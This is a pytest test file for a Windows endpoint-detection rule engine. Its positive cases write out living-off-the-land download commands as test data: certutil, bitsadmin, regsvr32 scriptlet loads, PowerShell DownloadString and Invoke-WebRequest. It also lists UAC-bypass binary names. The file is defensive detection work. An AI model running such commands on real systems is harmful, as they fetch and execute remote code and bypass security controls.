from __future__ import annotations

import pytest

from tecxe_agent.detection.process_rules import evaluate_process


def proc(**overrides):
    base = {
        "pid": 1234,
        "ppid": 4,
        "name": "explorer.exe",
        "exe": r"C:\Windows\explorer.exe",
        "cmdline": "explorer.exe",
        "username": "user",
        "parent_name": "",
        "parent_exe": "",
    }
    base.update(overrides)
    return base


def test_benign_process_has_no_indicators():
    result = evaluate_process(proc())
    assert result == {"indicators": [], "suspicious": False}


def test_non_dict_or_empty_is_safe():
    assert evaluate_process(None) == {"indicators": [], "suspicious": False}
    assert evaluate_process({}) == {"indicators": [], "suspicious": False}


@pytest.mark.parametrize("parent", ["WINWORD.EXE", "excel.exe", "powerpoint.exe", "outlook.exe"])
@pytest.mark.parametrize("child", ["cmd.exe", "powershell.exe", "wscript.exe", "cscript.exe", "mshta.exe"])
def test_office_spawns_shell_positive(parent, child):
    result = evaluate_process(proc(name=child, parent_name=parent, cmdline=child))
    assert "office_spawns_shell" in result["indicators"]
    assert result["suspicious"] is True


def test_office_spawns_shell_negative():
    assert "office_spawns_shell" not in evaluate_process(
        proc(name="notepad.exe", parent_name="explorer.exe", cmdline="notepad.exe")
    )["indicators"]
    assert "office_spawns_shell" not in evaluate_process(
        proc(name="WINWORD.EXE", parent_name="explorer.exe")
    )["indicators"]


@pytest.mark.parametrize(
    "cmdline",
    [
        "powershell.exe -enc SQBFAFgA",
        "powershell -EncodedCommand AAAA",
        "powershell.exe -e SQBFAFgA",
        "pwsh.exe -ec SQBFAFgA",
        "powershell -encodedcommand SQBFAFgA",
    ],
)
def test_encoded_command_positive(cmdline):
    result = evaluate_process(proc(name="powershell.exe", cmdline=cmdline))
    assert "script_engine_encoded_command" in result["indicators"]


@pytest.mark.parametrize(
    "cmdline",
    [
        "powershell.exe -ExecutionPolicy Bypass -File script.ps1",
        "powershell.exe -Encoding UTF8 -Command Get-Date",
        "powershell.exe Get-ChildItem",
        "pwsh.exe -NoProfile",
    ],
)
def test_encoded_command_negative(cmdline):
    assert "script_engine_encoded_command" not in evaluate_process(proc(name="powershell.exe", cmdline=cmdline))["indicators"]


def test_encoded_command_requires_script_engine():
    result = evaluate_process(proc(name="notepad.exe", cmdline="notepad.exe -enc AAAA"))
    assert "script_engine_encoded_command" not in result["indicators"]


@pytest.mark.parametrize(
    "exe",
    [
        r"C:\Users\alice\AppData\Local\Temp\evil.exe",
        r"C:\Users\alice\AppData\Roaming\evil.exe",
        r"C:\Users\alice\Downloads\evil.exe",
        r"C:\Users\Public\evil.exe",
        r"C:\ProgramData\evil.exe",
        r"C:\Temp\evil.exe",
    ],
)
def test_user_writable_path_positive(exe):
    name = exe.rsplit("\\", 1)[-1]
    result = evaluate_process(proc(name=name, exe=exe, cmdline=name))
    assert "execution_from_temp_user_writable" in result["indicators"]


@pytest.mark.parametrize(
    "exe",
    [
        r"C:\Windows\System32\notepad.exe",
        r"C:\Program Files\App\app.exe",
        r"C:\Windows\Templates\app.exe",
    ],
)
def test_user_writable_path_negative(exe):
    name = exe.rsplit("\\", 1)[-1]
    result = evaluate_process(proc(name=name, exe=exe, cmdline=name))
    assert "execution_from_temp_user_writable" not in result["indicators"]


@pytest.mark.parametrize(
    "name,cmdline",
    [
        ("certutil.exe", "certutil -urlcache -split -f http://example.com/a.exe a.exe"),
        ("bitsadmin.exe", "bitsadmin /transfer job http://example.com/a.exe C:\\a.exe"),
        ("mshta.exe", "mshta http://example.com/x.hta"),
        ("regsvr32.exe", "regsvr32 /s /n /u /i:http://example.com/x.sct scrobj.dll"),
        ("wmic.exe", "wmic process call create calc.exe"),
        ("rundll32.exe", "rundll32 javascript:alert(1)"),
        ("msbuild.exe", "msbuild.exe /p:Configuration=Release evil.proj"),
        ("installutil.exe", "installutil.exe /logfile=evil.exe"),
    ],
)
def test_lolbin_positive(name, cmdline):
    result = evaluate_process(proc(name=name, exe=rf"C:\Windows\System32\{name}", cmdline=cmdline))
    assert "living_off_land_binary" in result["indicators"]


def test_lolbin_negative():
    assert "living_off_land_binary" not in evaluate_process(
        proc(name="certutil.exe", exe=r"C:\Windows\System32\certutil.exe", cmdline="certutil.exe -dump")
    )["indicators"]
    assert "living_off_land_binary" not in evaluate_process(
        proc(name="notepad.exe", exe=r"C:\Windows\notepad.exe", cmdline="notepad.exe http://example.com")
    )["indicators"]


def test_lolbin_download_positive():
    p = proc(name="certutil.exe", cmdline="certutil -urlcache -split -f http://example.com/a.exe")
    assert "lolbin_download" in evaluate_process(p)["indicators"]
    p = proc(name="bitsadmin.exe", cmdline="bitsadmin /transfer myJob http://example.com/a.exe C:\\a.exe")
    assert "lolbin_download" in evaluate_process(p)["indicators"]
    p = proc(name="powershell.exe", cmdline="powershell -c (New-Object Net.WebClient).DownloadString('http://x')")
    assert "lolbin_download" in evaluate_process(p)["indicators"]
    p = proc(name="powershell.exe", cmdline="powershell iwr http://example.com/a.ps1")
    assert "lolbin_download" in evaluate_process(p)["indicators"]
    p = proc(name="powershell.exe", cmdline="powershell Invoke-WebRequest http://example.com")
    assert "lolbin_download" in evaluate_process(p)["indicators"]


def test_lolbin_download_negative():
    assert "lolbin_download" not in evaluate_process(
        proc(name="powershell.exe", cmdline="powershell Get-Process")
    )["indicators"]
    assert "lolbin_download" not in evaluate_process(
        proc(name="certutil.exe", cmdline="certutil -dump cert.cer")
    )["indicators"]


@pytest.mark.parametrize(
    "name,cmdline",
    [
        ("powershell.exe", "powershell.exe -w hidden -c Get-Date"),
        ("powershell.exe", "powershell.exe -WindowStyle Hidden -File x.ps1"),
        ("wscript.exe", "wscript.exe //B //Nologo script.vbs -w hidden"),
        ("mshta.exe", "mshta.exe /window:hidden javascript:1"),
    ],
)
def test_hidden_window_positive(name, cmdline):
    assert "hidden_window_script" in evaluate_process(proc(name=name, cmdline=cmdline))["indicators"]


def test_hidden_window_negative():
    assert "hidden_window_script" not in evaluate_process(
        proc(name="powershell.exe", cmdline="powershell.exe -NoProfile -File x.ps1")
    )["indicators"]
    assert "hidden_window_script" not in evaluate_process(
        proc(name="notepad.exe", cmdline="notepad.exe -w hidden")
    )["indicators"]


@pytest.mark.parametrize("keyword", ["fodhelper", "computerdefaults", "sdclt", "eventvwr"])
def test_uac_bypass_positive(keyword):
    cmd = rf"cmd.exe /c start {keyword}.exe"
    assert "uac_bypass_keywords" in evaluate_process(proc(name="cmd.exe", cmdline=cmd))["indicators"]


def test_uac_bypass_negative():
    assert "uac_bypass_keywords" not in evaluate_process(
        proc(name="cmd.exe", cmdline="cmd.exe /c dir")
    )["indicators"]
